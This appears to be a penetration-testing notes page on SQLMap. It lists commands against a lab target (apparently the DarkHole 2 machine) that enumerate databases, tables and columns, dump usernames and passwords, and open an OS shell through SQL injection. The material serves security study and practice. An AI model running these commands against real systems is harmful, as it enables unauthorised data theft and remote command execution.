---
description: >-
  SQLMap usage notes for detecting and exploiting SQL injection, enumerating databases, dumping data, and opening SQL shells.
icon: database
tags:
  - sqlmap
  - sql-injection
  - database-enumeration
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SQLMap

{% hint style="info" %}
**SQLMap** is an open-source penetration testing tool specifically designed to detect and exploit SQL injection vulnerabilities in web applications. It automates the process of detecting and exploiting SQL vulnerabilities by interacting with the underlying databases. SQLMap is used by IT security professionals and security researchers to assess the security of web applications by identifying and exploiting SQL-related security vulnerabilities.
{% endhint %}

## List databases:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --dbs --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2007).png" alt=""><figcaption></figcaption></figure>

## Search tables in a given database:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --tables --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2008).png" alt=""><figcaption></figcaption></figure>

## Find columns in a specific table:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2009).png" alt=""><figcaption></figcaption></figure>

## Dump users and passwords from the "users" table:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" -T users -C username,password --dump
```

<figure><img src="../../.gitbook/assets/image (2010).png" alt=""><figcaption></figcaption></figure>

## Console interactive :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --os-shell --batch
```

## Interesting parameters:

#### Indiquer le niveau de risque et de profondeur de l'attaque :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --dbms mysql --risk 3 --level 4
```

#### If we know the type of database with the parameter:

<pre class="language-bash"><code class="lang-bash"><strong>--dbms mysql
</strong></code></pre>

#### To test all types of attacks without request every time:

```bash
--batch
```

### All Notes

<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="injection-sql-sqlite-sqlmap.md">SQLite SQL Injection with SQLMap</a></td></tr><tr><td><a href="injection-sql-sqlmap-et-manuel.md">SQL Injection with SQLMap and Manual Testing</a></td></tr></tbody></table>
